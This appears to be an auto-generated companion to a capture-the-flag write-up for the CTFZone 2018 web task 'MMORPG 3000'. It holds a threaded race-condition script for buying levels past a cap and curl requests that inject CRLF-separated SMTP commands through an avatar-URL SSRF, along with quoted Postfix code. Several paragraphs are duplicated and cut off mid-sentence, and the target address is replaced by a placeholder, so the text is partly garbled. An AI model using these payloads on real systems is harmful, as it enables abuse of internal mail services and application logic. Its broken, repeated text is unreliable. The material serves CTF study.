# MMORPG 3000 (web, 2 solved, 470p)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-32F545F9DD3DC54C`
> Repository: p4-team/ctf
> Original path: 2018-07-21-ctfzone-quals/web_mmorpg/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-07-21-ctfzone-quals/web_mmorpg/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** 2018 07 21 Ctfzone Quals
**Difficulty:** 

## Description

In the task we gain access to a webpage where we can battle other players and gain experience, and in the process also gain levels. There is also donate page where we can provide details for a coupon, and by using such coupon we can gain money. With money we can buy levels in the game. Classic pay-to-win scenario. We get a free coupon to start with, so we have some data for analysis. When we use a coupon, we get intermediate stage, with coupon details in the cookie, and the coupon picture is displayed on the page.

## Concept

In the task we gain access to a webpage where we can battle other players and gain experience, and in the process also gain levels. There is also donate page where we can provide details for a coupon, and by using such coupon we can gain money. With money we can buy levels in the game. Classic pay-to-win scenario. We get a free coupon to start with, so we have some data for analysis. When we use a coupon, we get intermediate stage, with coupon details in the cookie, and the coupon picture is displayed on the page.

## Objective

Reproduce the documented solution for MMORPG 3000 (web, 2 solved, 470p) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Getting high level
- SSRF
- SSRF (command 2)
- SSRF (command 3)

## Tools

curl, python, file

## Phases

### analysis: Getting high level

Once we start buying levels it caps at 30 and the error says you can't go past that. But we guess that maybe there is some race condition here, and maybe it's possible to go above 30. With a new account we get some money and prepared 2 separate sessions and run a race script: We basically fire 100 threads for each of 2 sessions and try to buy level with them. We managed to get lvl 31 on one account and 32 on another, which is above 30, so it worked fine. Once this is done a new link appears in t

```python
import threading

import requests
from queue import Queue

max = 100
threads = Queue()
init_barrier = threading.Barrier(max * 2)

def lvlup(cookie):
    threads.get()
    init_barrier.wait()
    url = "http://web-03.v7frkwrfyhsjtbpfcppnu.ctfz.one/donate/lvlup"
    r = requests.get(url, cookies={"session": cookie})
    threads.task_done()

def worker2(index):
    lvlup("eyJ1aWQiOjUyOH0.DjXY-g.qjbHf51nmM7SzUbzkS_Ghu3vzxk")

def worker(index):
    lvlup("eyJ1aWQiOjUyOH0.DjXY2Q.76b4qhlA72cQ0CygdmkvhTJEdFI")

def race():
    for i in range(max):
        thread = threading.Thread(target=worker, args=[i])
        thread.daemon = True
        thread.start()
    for i in range(max):
        thread = threading.Thread(target=worker2, args=[i])
        thread.daemon = True
        thread.start()
    for i in range(max * 2):
        threads.put(i)
    threads.join()

race()
```

### analysis: SSRF

It took us a while to figure out what we could do with SSRF here. We noticed there is some lousy check for passing localhost or 127.0.0.1, but it could be easily bypassed using dns resolving to localhost or just using {target_ip}. This poined us into the direction of requesting something from localhost, but we didn't know what, and only http and https scheme was supported. To make matters worse we could not see any echo, if the result was not a picture. We could, however, see when certain link was

```bash
curl 'web-03.v7frkwrfyhsjtbpfcppnu.ctfz.one/user/avatar' -H 'Cookie: session=eyJ1aWQiOjE2NX0.DjfNgg.FM5Rbzw1uSiBvKx5L7YUoFpJsGk' --data 'url=http://{target_ip}%0d%0aHELO {target_ip}%0aMAIL FROM: %0aRCPT TO: %0aDATA%0aFROM: AAA@B.C%0aTO: SHALOM@P4.TEAM%0aSUBJECT: GIB%0d%0a.%0d%0a%0aQUIT%0a:25&action=save'
```

**Expected:** returns in the link, and therefore we could pass SMTP commands.

### analysis: SSRF (command 2)

It took us a while to figure out what we could do with SSRF here. We noticed there is some lousy check for passing localhost or 127.0.0.1, but it could be easily bypassed using dns resolving to localhost or just using {target_ip}. This poined us into the direction of requesting something from localhost, but we didn't know what, and only http and https scheme was supported. To make matters worse we could not see any echo, if the result was not a picture. We could, however, see when certain link was

```c
#define DEF_SMTPD_FORBID_CMDS    "CONNECT GET POST"

        /* Ignore smtpd_forbid_cmds lookup errors. Non-critical feature. */
        if (cmdp->name == 0) {
        state->where = SMTPD_CMD_UNKNOWN;
        if (is_header(argv[0].strval)
            || (*var_smtpd_forbid_cmds
         && string_list_match(smtpd_forbid_cmds, argv[0].strval))) {
                msg_warn("non-SMTP command from %s: %.100s",
                     state->namaddr, vstring_str(state->buffer));
                smtpd_chat_reply(state, "221 2.7.0 Error: I can break rules, too. Goodbye.");
                break;
            }
        }
```

**Expected:** returns in the link, and therefore we could pass SMTP commands.

### analysis: SSRF (command 3)

It took us a while to figure out what we could do with SSRF here. We noticed there is some lousy check for passing localhost or 127.0.0.1, but it could be easily bypassed using dns resolving to localhost or just using {target_ip}. This poined us into the direction of requesting something from localhost, but we didn't know what, and only http and https scheme was supported. To make matters worse we could not see any echo, if the result was not a picture. We could, however, see when certain link was

```bash
curl 'web-03.v7frkwrfyhsjtbpfcppnu.ctfz.one/user/avatar' -H 'Cookie: session=eyJ1aWQiOjE2NX0.DjfNgg.FM5Rbzw1uSiBvKx5L7YUoFpJsGk' --data 'url=https://{target_ip}%0d%0aHELO {target_ip}%0aMAIL FROM: %0aRCPT TO: %0aDATA%0aFROM: AAA@B.C%0aTO: SHALOM@P4.TEAM%0aSUBJECT: GIB%0d%0a.%0d%0a%0aQUIT%0a:25&action=save'
```

**Expected:** returns in the link, and therefore we could pass SMTP commands.

## Source

- Repository: `p4-team/ctf`
- Path: `2018-07-21-ctfzone-quals/web_mmorpg/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-07-21-ctfzone-quals/web_mmorpg/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
